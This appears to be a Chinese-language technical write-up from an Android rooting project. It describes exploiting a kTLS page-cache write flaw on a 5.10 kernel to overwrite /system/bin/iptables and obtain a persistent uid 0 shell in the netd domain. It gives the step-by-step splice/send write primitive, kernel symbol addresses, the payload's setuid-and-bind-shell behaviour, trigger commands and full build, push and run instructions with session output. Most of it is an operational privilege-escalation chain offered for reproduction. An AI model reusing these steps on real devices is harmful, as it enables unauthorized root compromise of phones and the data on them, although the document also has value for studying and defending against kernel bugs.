# 09 · DirtyWrap（CVE-2026-145930）→ uid 0 的 netd 域 root shell（127.0.0.1:45678）

这是本机上的**另一条 root 路线**，完成于 TimerRoot 路线之前（2026-12-20 上午）。
它不写内核内存，只写**文件页缓存**，然后让 netd 重新 `fork+exec` 一个被改写过的
`/system/bin/iptables`，从而在 `u:r:netd:s0` 域里拿到一个 uid 0 的常驻 shell。

## 0. 结论（TL;DR）

```
adb shell（uid 2000, u:r:shell:s0, Enforcing）
  ./dw_stage0 stage0     # DirtyWrap 改 /system/bin/iptables 页缓存 e_entry（1028 字节 payload）
  ./dw_stage0 trigger    # cmd netpolicy set restrict-background ... → netd 重新 fork iptables-restore
      [+] netd root shell is up on 127.0.0.1:45678
  ./dw_stage0 shell id
      Uid: 0 0 0 0 ; CapEff: 00000000000074ef ; CTX=u:r:netd:s0
```

- **uid = 0（DAC root）、域 `u:r:netd:s0`、SELinux 仍 Enforcing**；
- `CapEff = 0x74ef`（netd 的 capability 集：含 CAP_DAC_OVERRIDE/CAP_NET_ADMIN 等，
  **没有** CAP_SYS_MODULE、CAP_SYS_ADMIN、CAP_SYS_PTRACE）；
- shell 跑在 `127.0.0.1:45678` 上，**持续到重启**（或被 `restore` 掉页缓存）；
- 全程不需要写内核内存，也不需要内核模块；所有改动只在页缓存里，重启即消失。

## 1. 漏洞与原理（CVE-2026-145930，5.10 kTLS）

上游：`davidwkr/CVE-2026-145930`（kTLS `sk_msg` 复制游标）。在本机 104.2.0.226 的
内核 Image（boot.img 里 LZ4 legacy 解压，重建 220377 个符号）上核对：

| 检查项 | 结果 |
|---|---|
| kTLS 编入内核 | 是，内置：`tls_init` 0xffffffc011a572a0、`tls_sw_sendmsg` 0xffffffc011a59598、`tls_sw_do_sendpage` 0xffffffc011a5b8a4、`sk_msg_clone` 0xffffffc01191ce3c、`sk_msg_memcopy_from_iter` 0xffffffc01191ca0c |
| `struct sk_msg` 布局 | 与 5.10 主线一致：`start@0, curr@4, end@8, size@0xc, copybreak@0x10, copy@0x18, data[]@0x20`，`sizeof=0x2c8` |
| `tls_sw_do_sendpage()` 是否推进游标 | **不推进**（没有 2023 年的 `c5a595000e26` 修复）：函数里对 `msg_plaintext` 的写只有 `sge.offset/length` 与 `sg.end/size`，从不写 `sg.curr`(rec+0x1c)/`copybreak`(rec+0x28) |
| `tls_sw_sendmsg()` 拷贝前是否重设游标 | 没有：`sk_msg_clone()` 后直接 `sk_msg_memcopy_from_iter(msg_pl)`，中间没有对 `msg_pl` 的 store |
| `splice()` 是否走 `tls_sw_sendpage` | 是：`inet_sendpage → sk->sk_prot->sendpage`（偏移 0x78），`tls_init` 里 `sk->sk_prot = &tls_prots` |

因此在这台 5.10.43 上是**上游 5.10 的原始形态、不需要竞争、确定性路线**：

```
每页：
1. splice(目标文件 → pipe)                       # 取到该文件的 page-cache 页
2. splice(pipe → kTLS socket, SPLICE_F_MORE)     # slot 0 = 这个文件页，record 不 flush
3. send(kTLS socket, payload, MSG_MORE)          # memcopy 从 curr=0 开始 → 直接写进 slot 0 = 文件页
4. send(kTLS socket, "Z", 0)                     # flush 记录
5. pread(fd, ...) 校验
```

`struct sk_msg` 的 `curr/copybreak` 还是新记录初始化时的 0（即 slot 0 文件页的起点），
所以 `send` 的 payload 覆盖到文件页缓存上；磁盘文件不变，同一只读 fd 立刻 `pread` 能读到新内容。

细节：

- 只支持**页对齐**的写入（每块按 4 KiB 分页，不会跨页；`dw_chunk()` 处理 `pageleft`）；
- 每次写失败可重试（`dw_write_file()` 内 8 次）；
- 页缓存改动可以用 `posix_fadvise(DONTNEED)`（干净页会被丢掉，再从磁盘读回原文）或
  直接用原语写回原字节恢复，**重启必恢复**。

## 2. 适配（相对上游 PoC）

`src/dirtywrap/dirtywrap_510.c` 是给 5.10.43 的纯 C 适配版（静态 aarch64，无依赖）：

| 上游 | 本适配 |
|---|---|
| 先试 6.5+ `splice_to_socket` 路线、再回退竞争 | 直接走 5.10 的 `sendpage + sendmsg` 确定性路线 |
| Python + ctypes，x86-64 34 字节 shellcode 覆盖 `/bin/su` | 纯 C；只提供页缓存写原语 |
| 只覆盖一个 `e_entry` | 支持任意文件偏移、按 4 KiB 分页、逐页 `pread` 校验、失败重试 |

子命令：`check`（探测 kTLS 可用）、`demo`（自建文件写-校验-恢复自检）、
`write <file> <off> <hex>`（定向写某文件页缓存）。

## 3. 从页缓存写到 uid 0：stage 0 链

`src/dirtywrap/dw_stage0.c`（`dw_stage0` 二进制，静态 aarch64）把 DirtyWrap 原语用到
`/system/bin/iptables` 上：

### 3.1 `stage0`：改 `/system/bin/iptables` 的入口

- 用 `elf_entry_offset()` 从 ELF64 头解析 `e_entry` 的**文件偏移**（本机是 `0x27000`，
  页对齐）；不写死任何偏移/原始字节；
- 用 `kNetdPayload`（1028 字节，`src/dirtywrap/netd_payload.h`）覆盖 `e_entry` 起的内容；
- **保存原始 1028 字节**到 `/data/local/tmp/dwroot/iptables.orig` + `.meta`（供 `restore`）；
- 用 `pread()` 校验页缓存确实被改写。

`/system/bin/iptables` 是 `system_file`，shell 只读；SELinux 不会阻止你读它，而
DirtyWrap 绕过的正是“只读”→ 页缓存可写。

### 3.2 payload 干什么

`netd_shell_payload_v2`（来自 `HoneyWhiteCloud/DirtyWrap-Android`，1028 字节 GPL-2.0 衍生）：

- 是 freestanding 的 aarch64 shellcode，直接当作 `/system/bin/iptables` 的入口运行；
- 先应答 netd 的 `#PING` 存活探测（否则 netd 会以为子进程挂了再 fork 一个，把我们覆盖掉）；
- `setgroups(0)`、`setgid(0)`、`setuid(0)` 清掉附加组；
- 监听 `127.0.0.1:45678`，按行读命令 → `sh -c` 执行 → 回写输出。

### 3.3 `trigger`：让 netd 重新 fork 一个 iptables-restore

- 触发命令：`cmd netpolicy set restrict-background false`（再 `true`、`svc wifi disable/enable`
  轮流作为备用），会让 netd 的 `IptablesRestoreController` 发现子进程不在 → `forkAndExec`
  `/system/bin/iptables-restore`（以及 ip6tables-restore）；
- 新进程 **uid 0、`u:r:netd:s0`**，执行的正是页缓存里被改写的二进制 → payload 跑起来；
- `dw_stage0 trigger` 会等待并连接 `127.0.0.1:45678`，然后自动跑 `id; cat /proc/self/attr/current; getenforce`。

## 4. 实机结果（2026-12-20，ALN-AL80 104.2.0.226）

真机 adb（uid 2000、`u:r:shell:s0`、SELinux Enforcing）上的会话摘录：

```
/data/local/tmp/dw_stage0 stage0
  target: /system/bin/iptables e_entry file offset 0x27000 (page aligned)
  snapshot saved (1028 bytes) -> /data/local/tmp/dwroot/iptables.orig
  page cache patched and verified

/data/local/tmp/dw_stage0 trigger
  trigger: cmd netpolicy set restrict-background false
  [+] netd root shell is up on 127.0.0.1:45678

/data/local/tmp/dw_stage0 shell ...
  Uid: 0 0 0 0 ; CapEff: 00000000000074ef ; CTX=u:r:netd:s0
```

- 进程是 netd 侧重新 fork 的 `/system/bin/iptables-restore`（+ `ip6tables-restore`），
  执行的正是被改写的页缓存 → 载荷以 **uid 0、u:r:netd:s0** 运行，监听 `127.0.0.1:45678`；
- 之后设备上多次复跑都能重新拿回这个 shell（提示 `reusing existing snapshot`）。

### 4.1 这个 shell 能做什么 / 不能做什么

| 项 | 结果 |
|---|---|
| uid / gid | `Uid: 0 0 0 0`（DAC root） |
| 域 | `u:r:netd:s0`；SELinux **Enforcing** |
| CapEff | `0x74ef`（**没有** CAP_SYS_MODULE / CAP_SYS_ADMIN / CAP_SYS_PTRACE） |
| exec `/system/bin/sh` | 可以；**toybox applet 与 `/data/local/tmp/*` 均被拒绝**（netd 域没有那些 exec 规则） |
| 读 `/proc/kallsyms` | 不可 |
| `setenforce` / 写 `/sys/fs/selinux/enforce` / `load` | 拒绝（`avc: denied { write } … scontext=u:r:netd:s0 tcontext=u:object_r:selinuxfs:s0`；策略里 `security` 类没有任何 `setenforce`/`load_policy` allow） |
| 用这个 shell 直接 `init_module` | 不行：`CapEff=0x74ef` 无 CAP_SYS_MODULE；`/sys/module/kernel/parameters/sig_enforce` 也不存在（`CONFIG_MODULE_SIG_FORCE=y`） |
| tracefs（debugfs_tracing*） | netd 域没有任何 allow（连读都不行） |

结论：这是一个**真 uid 0 + netd 域 + netd 的 cap 集**的常驻 shell —— 适合做 netd
权限内的事（网络、iptables 等），但**不能**借此把 SELinux 关掉、也加载不了模块。
所以后来才需要 TimerRoot 的内核写原语来继续（见 `docs/02-timerroot.md`）。

## 5. 与 TimerRoot 路线的关系

- DirtyWrap 原语 = **文件页缓存写**（改 `/system/bin/iptables`、`/system/lib64/libc++.so` 等）；
  它不能写内核内存，改不了 `selinux_state` / `sig_enforce`。
- DirtyWrap 也用于给 TimerRoot 铺路：`dwpo_exp` / `dwtrace_exp` / `dwbridge_exp`（写 sysctl、
  打开 trace 事件、kmsg→trace 桥，见 `docs/02` 与 `docs/06`）。
- TimerRoot 原语 = **内核 8 字节写**（改 cred / avc 节点 / `sig_enforce`），之后加载了 BakaSU ko。
- 两条线都起于普通 `adb shell`（uid 2000），都不需要解锁 bootloader，都只存在于内存。

## 6. 恢复

```
/data/local/tmp/dw_stage0 restore      # 把原始 1028 字节写回页缓存（并用 pread 校验）
```
或直接重启设备（页缓存是内存态）。快照在 `/data/local/tmp/dwroot/iptables.orig`
（+ `iptables.meta`）。

## 7. 复现

```sh
# 编译（aarch64 静态）
cd src/dirtywrap
aarch64-linux-gnu-gcc -O2 -static -s -Wall -Wextra -o dirtywrap_510 dirtywrap_510.c
aarch64-linux-gnu-gcc -O2 -static -s -o dw_stage0 dw_stage0.c

# 推到设备（普通 adb shell 身份即可，不需要 root）
adb push dirtywrap_510 dw_stage0 /data/local/tmp/
adb shell 'chmod 755 /data/local/tmp/dirtywrap_510 /data/local/tmp/dw_stage0'

# 可选自检：kTLS 是否可用 / 页缓存写原语是否工作
adb shell '/data/local/tmp/dirtywrap_510 check'
adb shell '/data/local/tmp/dirtywrap_510 demo'

# 阶段 0：改 iptables 页缓存 → 触发 → 得到 netd 域 root shell
adb shell '/data/local/tmp/dw_stage0 stage0'
adb shell '/data/local/tmp/dw_stage0 trigger'
adb shell '/data/local/tmp/dw_stage0 shell id'
adb shell '/data/local/tmp/dw_stage0 status'
adb shell '/data/local/tmp/dw_stage0 restore'
```

## 8. QEMU 动态验证（主线 5.10.43）

真机结果之外，另在 QEMU 里用**同版本主线 Linux 5.10.43**（arm64，`CONFIG_TLS=y`、
`CONFIG_CRYPTO_GCM=y`，无补丁）以 uid 1000 非 root 运行 `dirtywrap_510 demo`，
一次通过（完整日志见 `logs/dirtywrap_qemu_test.log`）：

```
=== guest: Linux 5.10.43 aarch64
=== running exploit as uid 1000 (unprivileged)
[+] kTLS socket ready (TCP_ULP=tls, TLS_TX AES-GCM-128)
[+] page0 readback: "DIRTYWRAP@5.10.43 ALN-AL80 page0"
[+] page1 readback: "DIRTYWRAP@5.10.43 ALN-AL80 page1"
[+] restore check: original content back
RESULT: PASS
```

## 9. 文件与哈希

| 文件 | 说明 | md5 |
|---|---|---|
| `src/dirtywrap/dirtywrap_510.c` | 5.10.43 适配的页缓存写原语（check/demo/write） | — |
| `src/dirtywrap/dw_stage0.c` | stage0/trigger/shell/status/restore | — |
| `src/dirtywrap/netd_payload.h` | 1028 字节 netd 载荷（HoneyWhiteCloud/DirtyWrap-Android，GPL-2.0 衍生） | — |
| `src/dirtywrap/build.sh` | 编译脚本 | — |
| 编译产物 `dirtywrap_510` | 设备上跑的那份 | `1f03323ffff0dc355b7b188581c89590` |
| 编译产物 `dw_stage0` | 设备上跑的那份 | `ddfcba55c5a0fcd870147415c20f65b1` |

（二进制不随仓库分发，按上面的命令自行编译；`logs/dirtywrap_kernel_evidence.txt`
是 boot.img 反汇编证据，`logs/dirtywrap_qemu_test.log` 是 QEMU 自检日志。）
